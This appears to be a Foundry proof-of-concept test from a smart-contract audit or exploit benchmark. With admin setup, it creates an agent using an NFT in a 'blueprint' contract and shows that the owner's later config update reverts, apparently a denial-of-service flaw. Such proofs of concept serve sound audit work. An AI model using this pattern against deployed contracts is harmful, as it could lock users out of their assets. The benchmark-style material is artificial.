// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_293_L05_r1 is ExhibitHarness {
    MockERC721 nft;
    address user = address(0xB0B);
    uint256 tokenId = 1;
    bytes32 projId = keccak256("nft-proj");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        nft = new MockERC721();
        nft.mint(user, tokenId);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        vm.prank(user);
        bytes32 reqId = blueprint.createAgentWithNFT(
            projId, "proposal", address(0x1234), "url", tokenId
        );

        vm.prank(user);
        vm.expectRevert();
        blueprint.updateWorkerDeploymentConfig(
            address(mockToken), projId, reqId, "newconfig"
        );
    }
}
